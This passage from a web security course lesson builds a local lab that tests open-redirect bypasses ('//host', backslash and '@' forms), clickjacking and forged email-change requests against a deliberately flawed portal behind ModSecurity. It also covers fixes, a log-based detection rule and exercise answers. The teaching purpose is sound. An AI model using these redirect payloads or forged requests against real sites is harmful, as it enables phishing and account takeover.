The block puts ModSecurity and the Core Rule Set, blocking, in front of the found portal on port 21140, as in [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9), and sends this lesson's requests through it with `curl`, setting the headers a browser would send. It runs the test twice: at the default paranoia level 1, then at level 2. The clickjacking click itself isn't sent: it is the portal's own share request, and it reached the portal through the browser exactly as `dana`'s real click would.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/redirect && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21140 in front of the found portal, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21140
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /portal/ http://127.0.0.1:21141/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Make waf2.conf: the same configuration with one more line that sets paranoia level 2 before the rules load
sed 's#^Include /etc/modsecurity/crs/crs-setup.conf$#&\nSecAction "id:900000,phase:1,nolog,pass,t:none,setvar:tx.paranoia_level=2"#' waf/waf.conf > waf/waf2.conf
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: this lesson's requests to the firewall's port, with the headers a browser would add
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21140/portal
J=waf/cookies.txt
t() { call -o /dev/null -w "%{http_code} $1\n" "${@:2}"; }
t 'sign in, next=/datasets' -c $J "$W/login?user=dana&next=%2Fdatasets"
t 'next=http://localhost:21149/landing' "$W/login?user=dana&next=http%3A%2F%2Flocalhost%3A21149%2Flanding"
t 'next=//localhost:21149/landing' "$W/login?user=dana&next=%2F%2Flocalhost%3A21149%2Flanding"
t 'next=/\localhost:21149/landing' "$W/login?user=dana&next=%2F%5Clocalhost%3A21149%2Flanding"
t 'forged GET, email change' -b $J -H 'Sec-Fetch-Site: cross-site' -H 'Sec-Fetch-Dest: document' "$W/settings/email?email=get%40evil.example"
t 'forged POST, no token' -b $J -H 'Origin: http://127.0.0.1:21148' -H 'Sec-Fetch-Site: same-site' -d 'email=notoken%40evil.example' "$W/settings/email"
t 'forged POST, share' -b $J -H 'Origin: http://127.0.0.1:21148' -H 'Sec-Fetch-Site: same-site' -d '' "$W/share"
SH
# Start the found portal on 21141 in the background and wait for it
python3 portal_app.py found 21141 & APP=$!; wait_port 21141
# For each paranoia level: start Apache with that configuration, send the requests, stop Apache, summarize the audit log
for conf in waf.conf waf2.conf; do echo "=== $conf"; rm -f waf/audit.log; /usr/sbin/apache2 -f "$PWD/waf/$conf" -k start; wait_port 21140; bash waf-test.sh; /usr/sbin/apache2 -f "$PWD/waf/$conf" -k stop; sleep 1; python3 waflog.py waf/audit.log; done
# Stop the portal and wait for it to exit
kill $APP; wait 2>/dev/null
```

```text
=== waf.conf
302 sign in, next=/datasets
302 next=http://localhost:21149/landing
302 next=//localhost:21149/landing
302 next=/\localhost:21149/landing
200 forged GET, email change
200 forged POST, no token
200 forged POST, share
GET /portal/login?user=dana&next=%2Fdatasets HTTP/1.1 -> 302
GET /portal/login?user=dana&next=http%3A%2F%2Flocalhost%3A21149%2Flanding HTTP -> 302
GET /portal/login?user=dana&next=%2F%2Flocalhost%3A21149%2Flanding HTTP/1.1 -> 302
GET /portal/login?user=dana&next=%2F%5Clocalhost%3A21149%2Flanding HTTP/1.1 -> 302
GET /portal/settings/email?email=get%40evil.example HTTP/1.1 -> 200
POST /portal/settings/email HTTP/1.1 -> 200
POST /portal/share HTTP/1.1 -> 200
=== waf2.conf
302 sign in, next=/datasets
403 next=http://localhost:21149/landing
302 next=//localhost:21149/landing
302 next=/\localhost:21149/landing
200 forged GET, email change
200 forged POST, no token
200 forged POST, share
GET /portal/login?user=dana&next=%2Fdatasets HTTP/1.1 -> 302
GET /portal/login?user=dana&next=http%3A%2F%2Flocalhost%3A21149%2Flanding HTTP -> 403
    931130 Possible Remote File Inclusion (RFI) Attack: Off-Domain Reference/Link
GET /portal/login?user=dana&next=%2F%2Flocalhost%3A21149%2Flanding HTTP/1.1 -> 302
GET /portal/login?user=dana&next=%2F%5Clocalhost%3A21149%2Flanding HTTP/1.1 -> 302
GET /portal/settings/email?email=get%40evil.example HTTP/1.1 -> 200
POST /portal/settings/email HTTP/1.1 -> 200
POST /portal/share HTTP/1.1 -> 200
```

At paranoia level 1 every request passed, and no attack rule matched any of them. That is correct behavior: none of these requests contains anything a signature can call malicious. A `next` parameter holding a URL, an email change and a form without a token are all ordinary.

At level 2, rule 931130 blocked the one `next` value that holds a full URL to another host. Its pattern looks for a parameter that starts with a scheme such as `http://`, which is why `//localhost:21149/landing` and the backslash form passed level 2 as well, and those were the two that got past the found portal. The forged requests passed at both levels. Clickjacking and the forged email changes are about who caused a request, not what's in it, and the firewall can't know that. The fix lives in the application, and the evidence lives in the application's log and in the fetch metadata headers it records.

### Check your understanding

7. Which of the three gaps let a forged request work from the attacker's site even though the cookie was `SameSite=Lax`, and why?
8. Fetch metadata refused the same-site posts before their tokens were read. Why keep the session-bound token as well?
9. The firewall at paranoia level 2 blocked one open redirect value and passed two. What was different about the one it caught?

## Common mistakes

**Checking a URL by its text.** "Starts with `/`" and "starts with our address" both passed links to another host. Parse the value and compare its parts, or don't take the destination from the user at all.

**Thinking a token stops clickjacking.** The framed page holds the real token, and the user's click sends it. Only a framing header stops the frame.

**Treating `SameSite=Lax` as a CSRF defense on its own.** It does nothing for a `GET` that changes state or for a page on the same site. Keep the session-bound token and use `POST` for every change.

**Accepting a token without checking whose it is.** A token from a global list proves only that the portal issued it to someone. Bind it to the session.

**Expecting the firewall to catch these.** None of the forged requests contains an attack pattern, and the clickjacked click is the real one. The application's checks and its log carry this lesson.

## Try it

This exercise takes about 25 minutes. Work in `~/m21lab/redirect` for every part; all parts need the files from the first worked example (`ls portal_app.py pages.py browse.py portlog.py lab.sh` must list all five; if not, rerun that block). Part 2 also needs `forgeries.log`, the copy the forgeries example saved. Nothing here needs sudo or the network. If a block prints `port 21143 not ready` (or another port), or a service reports `Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f portal_app.py` and `pkill -f pages.py` and run the block again.

**Part 1: A check that compares the start of the URL**

Purpose: see a second text check fail in a different way.

Do: start the portal in `prefix` mode, which accepts any `next` that starts with its own address, and try two values.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start the prefix portal on 21143 and the other pages in the background
python3 portal_app.py prefix 21143 & APP=$!; python3 pages.py http://127.0.0.1:21143 & PAGES=$!
# Wait until the portal and the attacker's port answer
wait_port 21143; wait_port 21149
# Try the portal's own address, then the same text followed by @ and the attacker's host
$B redirect http://127.0.0.1:21143 http://127.0.0.1:21143/home 'http://127.0.0.1:21143@localhost:21149/landing'
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
```

```text
next=http://127.0.0.1:21143/home            -> http://127.0.0.1:21143/home
next=http://127.0.0.1:21143@localhost:21149/landing -> http://127.0.0.1:21143@localhost:21149/landing
```

Expected: the first value stays on the portal and the second ends on the attacker's page, at an address that still starts with the portal's. What does the URL parser make of the text before the `@`, and would the fixed portal's check have accepted this value?

If it differs: if the second line shows a Firefox error instead of a URL, the pages on 21149 weren't running; check that `pages.py` started.

**Part 2: A detection rule from the log**

Purpose: turn the fetch metadata the portal logs into an alert.

Do: list every request in the found portal's log that changed something (any `POST`, or a `GET` to the email route) and didn't come from the portal's own pages.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/redirect
# Print state-changing requests whose Sec-Fetch-Site wasn't same-origin, with their status and note
python3 -c "import json; [print(e['method'], e['path'][:40], e['status'], e['fetch_site'], e['note']) for e in map(json.loads, open('forgeries.log')) if (e['method'] == 'POST' or '/settings/email' in e['path']) and e['fetch_site'] != 'same-origin']"
```

```text
GET /settings/email?email=get@evil.example 200 cross-site EMAIL now get@evil.example
POST /settings/email 403 cross-site no session
POST /settings/email 200 same-site EMAIL now notoken@evil.example
POST /settings/email 200 same-site EMAIL now jdoetoken@evil.example
```

Expected: the four forgeries from the worked example, with `cross-site` or `same-site`. Would this rule have caught the clickjacked share, and if not, which other log field would?

**Part 3: Allowing your own origin**

Purpose: check whether `frame-ancestors 'self'` lets the same-site wiki frame the portal.

Do: make a copy of the portal that sends `'self'` instead of `'none'`, and repeat the clickjacking attack from the wiki.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Make portal_self.py: the portal with frame-ancestors 'self' instead of 'none'
sed "s/frame-ancestors 'none'/frame-ancestors 'self'/" portal_app.py > portal_self.py
# Start it in fixed mode on 21144 and the other pages in the background
python3 portal_self.py fixed 21144 & APP=$!; python3 pages.py http://127.0.0.1:21144 & PAGES=$!
# Wait until the portal and the wiki answer
wait_port 21144; wait_port 21148
# Show the framing header, then click the decoy on the wiki
call -o /dev/null -D - http://127.0.0.1:21144/home | grep -i 'frame-ancestors'; $B clickjack http://127.0.0.1:21144 http://127.0.0.1:21148/clickjack
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
```

```text
Content-Security-Policy: frame-ancestors 'self'
the hidden frame shows: Firefox Can’t Open This Page
127.0.0.1:21148/clickjack                        then dana's home says: signed in as dana | email dana@lab.test | record 7 private
```

Expected: Firefox refuses the frame and record 7 stays private. Why does `'self'` refuse a page on the same site?

**Part 4: Which layer stopped what**

Purpose: put the lesson's attacks against the fixes in one view.

Do: make a table with one row per attack (the `//` redirect, the backslash redirect, the clickjacked share from the wiki, the `GET` email change, the token-less `POST` from the wiki, the `POST` with `jdoe`'s token). Columns: worked against the found portal (yes or no); the fix that stopped it; what the portal's log shows; whether the firewall at paranoia level 2 blocked it.

## Summary

- An open redirect turns a link to your site into a link to someone else's. Checks on the text of the URL miss `//host`, `/\host` and `yourhost@otherhost`; parse it and accept only a local path.
- Clickjacking hides your real page in a frame on another page and steals a real click. A token doesn't help, because the click sends the real token.
- `Content-Security-Policy: frame-ancestors 'none'` (or `X-Frame-Options: DENY` for older browsers) stops the frame. `'self'` still refuses a page on another origin of the same site.
- `SameSite=Lax` stops a cross-site `POST` and nothing on the same site. A state change reachable by `GET` gets past it from anywhere.
- An anti-CSRF token works only if it is always required and bound to the session.
- Fetch metadata headers say where a request came from. Refusing state changes that aren't `same-origin` is a strong extra layer, with an `Origin` check as the fallback.
- The firewall saw almost none of this: these requests look ordinary. The application's checks stop them, and its log of `Sec-Fetch-Site`, `Sec-Fetch-Dest` and `Origin` shows them.

### Key terms

- **Open redirect:** A flaw where an application sends the browser to a destination taken from a request without checking that the destination is one the application intends.
- **Clickjacking:** An attack where a page loads another site's page in a frame, hides or disguises it, and lines up something the user will click with a button in the hidden page, so the click lands on the framed site.
- **Fetch metadata headers:** The `Sec-Fetch-*` request headers a browser adds to say where a request came from (`Sec-Fetch-Site`) and what it's for (`Sec-Fetch-Dest`, `Sec-Fetch-Mode`).

## Check your answers

1. **Firefox reads `//` as "this scheme, another host".** A value starting with `//` is a scheme-relative URL: `//localhost:21149/landing` means `http://localhost:21149/landing` on an `http` page. The check saw a leading `/`; the browser saw a host.
2. **A trusted-looking link.** The link starts with the real site's address, so a user, a mail filter or a browser warning sees a known name, and the landing page can ask for a password. OWASP and CWE-601 both name phishing as the main use.
3. **Because the browser parses, and the check must agree with it.** Looking for `http` misses `//host` and the backslash form, which name a host without a scheme. Splitting the value into scheme, host and path and accepting only a path with no host matches what the browser will do.
4. **The click was genuine.** The hidden frame was the real share page in Dana's real session, holding its real token. Her click sent a same-origin `POST` with that token; nothing was forged for the token to catch.
5. **`SameSite=Lax` withheld the cookie from the cross-site frame.** From `localhost:21149` the frame had no session and showed `sign in first`. The wiki is on the same site, so `SameSite` didn't apply and the frame was signed in.
6. **The browser must fetch the page to read its headers.** The `GET` with `dest=iframe` shows that some page tried to frame the share page. With the fix it failed, but repeated attempts, or attempts from an unknown origin, are worth an alert.
7. **The `GET` route.** `Lax` sends the cookie with a cross-site top-level navigation that uses a safe method. Opening `/settings/email?email=...` is exactly that, and the found portal changed state on it.
8. **Fetch metadata isn't always there.** Not every browser sends the headers, and a request from a tool may have neither them nor an `Origin`. The bound token is still required in every case, so one layer missing or wrong doesn't open the route.
9. **It held a full URL with a scheme.** Rule 931130 looks for a parameter starting with something like `http://`. `//localhost:21149/landing` and `/\localhost:21149/landing` have no scheme, so its pattern can't match them.

**Try it answers.**

1. The real run ended at `http://127.0.0.1:21143/home` and then at `http://127.0.0.1:21143@localhost:21149/landing`, the attacker's landing page. **The text before `@` is read as user information, credentials for the host that follows, and the host is `localhost:21149`.** The URL Standard names it the `invalid-credentials` validation error, and the prefix check, comparing text, never saw it. The fixed check rejects any value with a scheme or a host, so it would have sent Dana to `/home`.
2. The real run listed four lines: the `GET` change (`cross-site`, 200), the attacker's `POST` (`cross-site`, 403, `no session`) and the two wiki posts (`same-site`, 200). **The clickjacked share isn't there: it was a real `same-origin` click.** The share page's `GET` with `dest=iframe` from `same-site` is what catches it.
3. The real run showed `frame-ancestors 'self'` and `the hidden frame shows: Firefox Can’t Open This Page`, and record 7 stayed private. **`'self'` means the page's own origin: scheme, host and port.** The wiki on 21148 is the same site but a different origin, so it may not frame the portal on 21144.
4. **A model table.** `//` redirect: found yes; fixed by parsing in `safe_next`; log shows `next` with `//` and `redirect to //...`; firewall level 2 passed it. Backslash redirect: the same, firewall passed. Clickjacked share: yes from the wiki; fixed by `frame-ancestors`; log shows the `GET /share` with `dest=iframe`; firewall passed the click. `GET` email change: yes from anywhere; fixed by `POST` only (405); log shows a `GET` with `email=` and `cross-site`; firewall passed. Token-less `POST` from the wiki: yes; fixed by fetch metadata and the required token; log shows `same-site` and a foreign `Origin`; firewall passed. Joe Doe's (`jdoe`) token: yes; fixed by fetch metadata and the session-bound token; same log signs; firewall passed.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, [CVE-2023-2533](https://nvd.nist.gov/vuln/detail/CVE-2023-2533), read through the NVD API on December 3, 2026 (PaperCut NG/MF cross-site request forgery, an administrator with a current login session, NVD score 8.8), and CISA's [Known Exploited Vulnerabilities catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) (JSON feed version 2026.12.03: added July 28, 2025).
- OWASP Cheat Sheet Series: [Unvalidated Redirects and Forwards](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html) (phishing value, avoid or map destinations, parse and compare, reject userinfo), [Clickjacking Defense](https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html) (`frame-ancestors`, `X-Frame-Options`, `SameSite` and its limits) and [Cross-Site Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) (reject a missing token, bind it to the session, no state change by `GET`, `Sec-Fetch-Site` as the primary signal with an `Origin` fallback, XSS defeats every CSRF defense).
- MDN Web Docs: [X-Frame-Options](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options), [CSP frame-ancestors](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/frame-ancestors), [Sec-Fetch-Site](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site) and [Set-Cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie) (`SameSite=Lax` and top-level navigation with a safe method).
- WHATWG, [URL Standard](https://url.spec.whatwg.org/): the `invalid-reverse-solidus` and `invalid-credentials` validation errors (the first 100,000 characters of the page were read).
- Python documentation, [urllib.parse](https://docs.python.org/3/library/urllib.parse.html): `urlsplit`.
- MITRE CWE: [CWE-601](https://cwe.mitre.org/data/definitions/601.html) URL Redirection to Untrusted Site, [CWE-1021](https://cwe.mitre.org/data/definitions/1021.html) Improper Restriction of Rendered UI Layers or Frames, [CWE-352](https://cwe.mitre.org/data/definitions/352.html) Cross-Site Request Forgery; and [OWASP Top 10 A01:2025 Broken Access Control](https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/), which maps CWE-601 and CWE-352.
- Firefox ESR 153.6.0esr, geckodriver 0.37.1 and Selenium 4.52.0, run on December 3, 2026: every redirect, frame, cookie and fetch metadata value shown. Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3: rule 931130 and the paranoia levels.

---

Previous: [sqlmap and NoSQL injection](21-13_sqlmap-and-nosql-injection.md) (Lesson 21.13)

[Module 21 overview](00_Module_overview.md)

Next: [Cross-origin reads: CORS, JSONP and postMessage](21-15_cross-origin-reads-cors-jsonp-and-postmessage.md) (Lesson 21.15)
